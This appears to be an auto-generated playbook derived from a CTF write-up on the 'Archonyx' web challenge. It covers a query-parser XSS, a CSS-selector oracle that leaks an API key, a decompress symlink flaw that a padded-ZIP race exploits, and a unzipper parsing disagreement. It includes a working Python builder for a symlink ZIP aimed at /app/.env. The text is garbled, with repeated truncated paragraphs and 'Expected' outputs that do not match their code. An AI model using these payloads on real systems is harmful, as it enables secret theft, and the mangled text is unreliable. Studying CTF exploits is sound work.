# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-961B616779650879`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: web/Archonyx/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Archonyx/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Archonyx 11th June 2026 Prepared By: mushroomwasp Challenge Author(s): mushroomwasp Difficulty: Medium

## Concept

Source file: node_modules/decompress/index.js The decompress package handles extraction of ZIP and TAR archives. When processing extracted entries, it distinguishes between files, directories, links, and symlinks. Let's read the critical code path in the extractFile function: The preventWritingThroughSymlink guard at the top only runs for type === 'file'. When the entry type is 'symlink', the code jumps straight to fsP.symlink(x.linkname, dest): creating a symlink with x.linkname taken directly from the archive entry without any validation of where it points. Compare this to the safeMakeDir function earlier in the same file, which does validate directory paths: Directories are validated agai

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- JavaScript and Node.js source-code review
- Understanding of ZIP binary format internals (local headers, central directory, EOCD)
- CSS injection and cross-origin side-channel techniques
- Race condition exploitation via asynchronous post-response validation

## Tools

python, file, dig

## Phases

### exploitation: Analyzing the source code

The challenge ships quite a few files, but some stand out immediately: routes/api.js: API routes for key retrieval, file uploads, and vault access. routes/pages.js: page renders including the dashboard, report form, and widget iframes. routes/admin.js: ledgermaster routes gated by requireRole('ledgermaster'). controllers/apiController.js: upload handling, file serving, and the URL-based download endpoint. controllers/adminController.js: the Less CSS compiler endpoint. controllers/pageController.

```javascript
// services/bot.js
async function visit(url) {
  const token = <REDACTED_SECRET> username: 'bot', role: 'warden' }, jwtSecret);
  // ...
  await page.setCookie({ name: 'token', value: token, url: `http://${appHost}:${port}/`, httpOnly: true });
  await page.goto(url, { waitUntil: 'load', timeout: 10000 });
  await new Promise(r => setTimeout(r, 60000));
}
```

**Expected:** returns the caller's API key.

### exploitation: Analyzing the source code (command 2)

The challenge ships quite a few files, but some stand out immediately: routes/api.js: API routes for key retrieval, file uploads, and vault access. routes/pages.js: page renders including the dashboard, report form, and widget iframes. routes/admin.js: ledgermaster routes gated by requireRole('ledgermaster'). controllers/apiController.js: upload handling, file serving, and the URL-based download endpoint. controllers/adminController.js: the Less CSS compiler endpoint. controllers/pageController.

```javascript
// controllers/pageController.js:9-16
exports.dashboard = (req, res) => {
  if (!req.user) return res.redirect('/enter');
  const theme = req.query.theme;
  if (theme && !allowedThemes.includes(theme)) {     // server validates theme
    return res.status(400).send('Invalid theme');
  }
  res.render('ledger', { user: req.user, query: req.query });
};
```

**Expected:** returns the caller's API key.

### exploitation: Analyzing the source code (command 3)

The challenge ships quite a few files, but some stand out immediately: routes/api.js: API routes for key retrieval, file uploads, and vault access. routes/pages.js: page renders including the dashboard, report form, and widget iframes. routes/admin.js: ledgermaster routes gated by requireRole('ledgermaster'). controllers/apiController.js: upload handling, file serving, and the URL-based download endpoint. controllers/adminController.js: the Less CSS compiler endpoint. controllers/pageController.

```javascript
// views/ledger.ejs:212-216
var params = new URLSearchParams(window.location.search);  // browser re-parses the URL
var theme = params.get('theme');
if (theme) {
  document.getElementById('theme-display').innerHTML = theme;  // innerHTML sink!
}
```

**Expected:** returns the caller's API key.

### analysis: The parsing differential

Express supports two query parser modes. The application explicitly sets extended mode in app.js: In extended mode, Express delegates query string parsing to the qs library. qs treats bracket syntax as object notation: a key containing [ and ] is parsed as a nested object property rather than a literal key name. The browser's URLSearchParams has no such behavior: it treats the entire key literally. Further reading: The qs library's parsing documentation explains how bracket notation works. This

```javascript
app.set('query parser', 'extended');
```

**Expected:** returns the first theme= value: ]=1: our injected content.

### analysis: The parsing differential (command 2)

Express supports two query parser modes. The application explicitly sets extended mode in app.js: In extended mode, Express delegates query string parsing to the qs library. qs treats bracket syntax as object notation: a key containing [ and ] is parsed as a nested object property rather than a literal key name. The browser's URLSearchParams has no such behavior: it treats the entire key literally. Further reading: The qs library's parsing documentation explains how bracket notation works. This

```bash
/ledger?theme=%5D=1&theme=dark
```

**Expected:** returns the first theme= value: ]=1: our injected content.

### analysis: Building a CSS oracle

We have CSS injection but no script execution. That's enough. CSS attribute selectors can match on partial attribute values: the ^= selector matches the beginning of an attribute: If a div with data-content starting with "a" exists, the browser fires a request to /some-endpoint. If the attribute doesn't match, no request is made. One bit of information per CSS rule: a boolean oracle. The convoy-log iframe already writes API data into the parent page's data-content attribute. The missing piece is

Documented artifact:
div[data-content^="a"] { background: url(/some-endpoint) }

**Expected:** returns the bot's API key.

### analysis: Building a CSS oracle (command 2)

We have CSS injection but no script execution. That's enough. CSS attribute selectors can match on partial attribute values: the ^= selector matches the beginning of an attribute: If a div with data-content starting with "a" exists, the browser fires a request to /some-endpoint. If the attribute doesn't match, no request is made. One bit of information per CSS rule: a boolean oracle. The convoy-log iframe already writes API data into the parent page's data-content attribute. The missing piece is

Documented artifact:
?record=../relay-key%3F

**Expected:** returns the bot's API key.

### analysis: Building a CSS oracle (command 3)

We have CSS injection but no script execution. That's enough. CSS attribute selectors can match on partial attribute values: the ^= selector matches the beginning of an attribute: If a div with data-content starting with "a" exists, the browser fires a request to /some-endpoint. If the attribute doesn't match, no request is made. One bit of information per CSS rule: a boolean oracle. The convoy-log iframe already writes API data into the parent page's data-content attribute. The missing piece is

Documented artifact:
div[data-content^="a"] { background: url(/some-endpoint) }

**Expected:** returns the bot's API key.

### analysis: The vulnerability: `decompress@4.2.1`: unvalidated symlink target

Source file: node_modules/decompress/index.js The decompress package handles extraction of ZIP and TAR archives. When processing extracted entries, it distinguishes between files, directories, links, and symlinks. Let's read the critical code path in the extractFile function: The preventWritingThroughSymlink guard at the top only runs for type === 'file'. When the entry type is 'symlink', the code jumps straight to fsP.symlink(x.linkname, dest): creating a symlink with x.linkname taken directly

```javascript
// node_modules/decompress/index.js:96-122
.then(realOutputPath => {
  // IMPORTANT: this guard only runs for type === 'file'
  // It checks if the destination path traverses through an existing symlink
  // This is meant to prevent writing file contents through a malicious symlink
  if (x.type === 'file') {
    return preventWritingThroughSymlink(dest, realOutputPath);
  }

  // For ALL other types (symlink, link, directory): no validation at all!
  return realOutputPath;
})
.then(() => {
  if (x.type === 'link') {
    return fsP.link(x.linkname, dest);    // hard link: also unvalidated, but less useful
  }

  if (x.type === 'symlink' && process.platform === 'win32') {
    return fsP.link(x.linkname, dest);    // Windows fallback: uses hard link instead
  }

  if (x.type === 'symlink') {
    // HERE: creates a symlink where x.linkname is the TARGET and dest is where the link is placed
    // x.linkname comes directly from the archive entry: completely attacker-controlled
    // No check on whether linkname points outside the extraction directory
    // No check on whether it's an absolute path
    // No check on whether the target even exists
    return fsP.symlink(x.linkname, dest);
  }

  return fsP.writeFile(dest, x.data, {mode});
})
```

**Expected:** output path.

### analysis: The vulnerability: `decompress@4.2.1`: unvalidated symlink target (command 2)

Source file: node_modules/decompress/index.js The decompress package handles extraction of ZIP and TAR archives. When processing extracted entries, it distinguishes between files, directories, links, and symlinks. Let's read the critical code path in the extractFile function: The preventWritingThroughSymlink guard at the top only runs for type === 'file'. When the entry type is 'symlink', the code jumps straight to fsP.symlink(x.linkname, dest): creating a symlink with x.linkname taken directly

```javascript
// node_modules/decompress/index.js:22-35
const safeMakeDir = (dir, realOutputPath) => {
  return fsP.realpath(dir)
    .catch(_ => {
      const parent = path.dirname(dir);
      return safeMakeDir(parent, realOutputPath);
    })
    .then(realParentPath => {
      // Directories get this check: is the resolved path inside the output directory?
      if (realParentPath.indexOf(realOutputPath) !== 0) {
        throw (new Error('Refusing to create a directory outside the output path.'));
      }
      return makeDir(dir).then(fsP.realpath);
    });
};
```

**Expected:** output path.

### analysis: Winning the race

The challenge's /api/fetch endpoint calls download(url, extractDir, { extract: true }), which internally uses decompress. After extraction completes, the response is sent immediately, and validateExtractedFiles runs on the next event loop tick via setImmediate(). That cleanup function will delete non-image files: including our symlink. But there's a window between extraction finishing and cleanup running, and we can widen it by padding the ZIP. A ZIP with 120 padding PNG files (~512KB each, tota

```python
PIXEL_PNG = (
    b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01'
    b'\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDATx\x9cc\xf8\x0f\x00'
    b'\x00\x01\x01\x00\x05\x18\xd8N\x00\x00\x00\x00IEND\xaeB`\x82'
) + b'\x00' * (512 * 1024)  # padded to ~512 KB to widen the race window

def make_symlink_zip(name, target, padding=120):
    buf = io.BytesIO()
    zf  = zipfile.ZipFile(buf, 'w', zipfile.ZIP_STORED)
    for i in range(padding):                 # 120 × 512 KB ≈ 60 MB -> long extraction time
        zf.writestr(f'<REDACTED_FLAG>.png', PIXEL_PNG)
    zi = zipfile.ZipInfo(name)
    zi.create_system = 3                     # Unix
    zi.external_attr = 0o120777 << 16        # symlink file type
    zf.writestr(zi, target)                  # entry data = symlink target path
    zf.close()
    return buf.getvalue()

sym_zip = make_symlink_zip('z_link', '/app/.env')
```

**Expected:** returns the contents of /app/.

### analysis: The vulnerability: `unzipper@0.12.3`: central directory vs. streaming parser disagreement

A ZIP file has two "tables of contents." The local file headers appear sequentially before each file's data, and the central directory at the end of the file lists all entries again. Legitimate ZIP tools write both in sync: but nothing in the format enforces it. unzipper.Open.buffer() (used for validation) seeks to the end of the file, reads the End of Central Directory record, and iterates entries listed in the central directory. It only sees what the manifest claims. unzipper.Extract() (used f

```javascript
// node_modules/unzipper/lib/parse.js:175-206

// If bit 3 of flags is NOT set, or if compressedSize is already known (>0),
// the parser knows the exact byte length of the compressed data
const fileSizeKnown = !(vars.flags & 0x08) || vars.compressedSize > 0;

if (fileSizeKnown) {
  // Read exactly compressedSize bytes, then look for the next PK signature
  entry.size = vars.uncompressedSize;
  eof = vars.compressedSize;
} else {
  // Size unknown: scan forward for the data descriptor signature 0x08074b50
  // This 4-byte sentinel marks the end of the compressed data
  eof = Buffer.alloc(4);
  eof.writeUInt32LE(0x08074b50, 0);
}

return new Promise(function(resolve, reject) {
  pipeline(
    self.stream(eof),    // read until eof (either byte count or sentinel)
    inflater,            // decompress
    entry,               // output
    function (err) {
      if (err) {
        return reject(err);
      }
      // After consuming one entry, the main loop returns to look for
      // the next PK\x03\x04 signature: even if that entry isn't in the central directory
      return fileSizeKnown ? resolve(fileSizeKnown) : self._processDataDescriptor(entry).then(resolve).catch(reject);
    }
  );
});
```

**Expected:** // node_modules/unzipper/lib/parse.js:91-106
Parse.prototype._readFile = function () {
  const self = this;
  // Pull exactly 26 bytes: the fixed-size portion of a local file header
  // (after the 4-byte PK\x03\x04 signature which was already consumed)
  return self.pull(26).then(function(data) {
    const vars = parseBuffer.parse(data, [
      ['versionsNeededToExtract', 2],   // minimum ZIP version to extract
      ['flags', 2],                      // bit flags: bit 3 means sizes are in a data descriptor
      ['compressionMethod', 2],          // 0=stored, 8=deflated
      ['lastModifiedTime', 2],
      ['lastModifiedDate', 2],
      ['crc32', 4],
      ['compressedSize', 4],             // if flags bit 3 is set, this may be 0
      ['uncompressedSize', 4],
      ['fileNameLength', 2],             // how many bytes to read for the filename
      ['extraFieldLength', 2],           // how many bytes of extra data follow the filename
    ]);
    // The parser then reads fileNameLengt

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `web/Archonyx/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Archonyx/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
